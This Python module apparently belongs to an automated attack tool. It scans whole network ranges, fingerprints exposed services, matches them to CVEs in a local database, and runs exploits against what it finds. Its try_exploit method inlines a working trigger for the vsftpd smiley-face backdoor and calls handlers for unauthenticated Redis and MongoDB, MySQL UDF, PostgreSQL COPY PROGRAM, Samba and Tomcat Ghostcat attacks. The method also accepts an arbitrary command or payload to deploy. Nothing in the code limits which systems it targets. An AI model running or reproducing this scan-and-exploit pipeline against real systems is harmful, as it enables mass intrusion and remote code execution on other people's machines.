import asyncio, sqlite3, re, os, json, socket, ssl
from . import fast_engine, exploit_http, exploit_ssh, exploit_smb, exploit_db

DEFAULT_PORTS = [21, 22, 23, 25, 53, 80, 110, 139, 143, 389, 443, 445,
                 993, 995, 1433, 1521, 2049, 2375, 3000, 3306, 3389,
                 5000, 5432, 5601, 6379, 7001, 8000, 8009, 8080, 8081,
                 8443, 8888, 9000, 9200, 9300, 11211, 27017, 50000]

SSH_RE = re.compile(r"SSH-([\d\.]+)")


def _db_path():
    return os.path.join(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__))), "cves.db")


class SmartEngine:
    def __init__(self, db_path=None):
        self.db_path = db_path or _db_path()
        self.db = (sqlite3.connect(self.db_path)
                   if os.path.exists(self.db_path) else None)

    def fingerprint(self, port, banner, http_server=""):
        blob = ((banner or "") + " " + (http_server or "")).lower()
        product, version = None, None
        if port == 22 or "ssh-" in blob:
            m = SSH_RE.search(banner or "")
            if m:
                version = m.group(1)
            product = "openssh"
        elif port == 21 or "220" in blob:
            for p in ("vsftpd", "proftpd", "filezilla", "pure-ftpd"):
                if p in blob:
                    product = p.replace("-ftpd", "ftpd")
                    mv = re.search(r"[\d\.]+", blob)
                    version = mv.group(0) if mv else None
                    break
        elif http_server:
            low = http_server.lower()
            for p in ("apache", "nginx", "tomcat", "jboss", "jenkins",
                      "drupal", "wordpress", "struts", "kibana", "jira",
                      "confluence", "exchange", "citrix", "fortinet",
                      "pulse", "elasticsearch", "log4j", "shellshock"):
                if p in low:
                    product = p
                    mv = re.search(r"[\d\.]+", http_server)
                    version = mv.group(0) if mv else None
                    break
        elif port == 445:
            product = "samba"
        elif port == 6379:
            product = "redis"
        elif port == 27017:
            product = "mongodb"
        elif port == 9200:
            product = "elasticsearch"
        elif port == 3306:
            product = "mysql"
        elif port == 5432:
            product = "postgres"
        elif port == 5601:
            product = "kibana"
        elif port == 8080 and "http" in blob:
            product = "apache"
        return product, version

    def match_cve(self, product, version, port):
        if not self.db or not product:
            return []
        rows = self.db.execute(
            "SELECT cve,severity,exploit_template,category,description "
            "FROM services WHERE product=? AND port=? AND "
            "(version_pattern='.*' OR ? LIKE '%'||version_pattern||'%')",
            (product, port, version or "")).fetchall()
        return [{"cve": r[0], "severity": r[1], "template": r[2],
                 "category": r[3], "description": r[4]} for r in rows]

    async def scan_host(self, ip, ports=None):
        ports = ports or DEFAULT_PORTS
        fe = fast_engine.FastEngine(concurrency=256)
        live = await fe.scan(ip + "/32", ports)
        findings = []
        for _, port in live:
            banner = await fe.banner_grab(ip, port, timeout=1.5)
            http_server = ""
            if port in (80, 443, 8000, 8080, 8443, 8888):
                scheme = "https" if port in (443, 8443) else "http"
                _, srv, _ = await fe.http_probe(f"{scheme}://{ip}:{port}/")
                http_server = srv
            product, version = self.fingerprint(port, banner, http_server)
            cves = self.match_cve(product, version, port)
            findings.append({
                "ip": ip, "port": port, "banner": banner[:200],
                "http_server": http_server,
                "product": product, "version": version, "cves": cves})
        fe.close()
        return findings

    async def scan_network(self, cidr, ports=None):
        import ipaddress
        net = ipaddress.ip_network(cidr, strict=False)
        fe = fast_engine.FastEngine(concurrency=1024)
        live = await fe.scan(cidr, ports or [22, 80, 443, 445, 8080, 8443])
        hosts = sorted({ip for ip, _ in live})
        fe.close()
        results = []
        for h in hosts:
            results.extend(await self.scan_host(h, ports))
        return results

    def try_exploit(self, finding, payload_path=None, deploy_cmd=None):
        cves = finding.get("cves") or []
        if not cves:
            return {"skip": "no cve"}
        best = cves[0]
        template = best["template"]
        ip, port = finding["ip"], finding["port"]
        cmd = deploy_cmd or "id"
        try:
            if template == "vsftpd_smiley":
                s = socket.create_connection((ip, port), timeout=5)
                s.sendall(b"USER anonymous:)\r\n")
                s.sendall(b"PASS anonymous\r\n")
                s.sendall(b"id\r\n")
                out = s.recv(2048)
                s.close()
                return {"template": template,
                        "out": out.decode("utf-8", "replace"),
                        "verified": "uid=" in out.decode("utf-8", "replace")}
            if template == "redis_unauth":
                return exploit_db.redis_unauth(ip, port, cmd=cmd)
            if template == "mongo_unauth":
                return exploit_db.mongo_unauth(ip, port)
            if template == "mysql_udf_rce":
                return exploit_db.mysql_udf(ip, port)
            if template == "pg_copy_program":
                return exploit_db.pg_copy_program(ip, port)
            if template == "samba_usermap":
                return exploit_smb.samba_usermap(ip, cmd=cmd)
            if template == "samba_is_known_pipe":
                return exploit_smb.samba_is_known_pipe(
                    ip, payload_path=payload_path)
            if template == "ssh_user_enum":
                return exploit_http.ssh_user_enum(ip, port)
            if template == "ssh_hostkey_leak":
                return exploit_http.ssh_hostkey_leak(ip, port)
            if template == "tomcat_ghostcat":
                return exploit_http.tomcat_ghostcat(ip, port)
            if template in exploit_http.TEMPLATES:
                scheme = "https" if port in (443, 8443) else "http"
                return exploit_http.run_verified(
                    template, f"{scheme}://{ip}:{port}/", cmd=cmd)
            return {"skip": "no handler", "template": template}
        except Exception as e:
            return {"error": str(e), "verified": False}

    def close(self):
        if self.db:
            self.db.close()
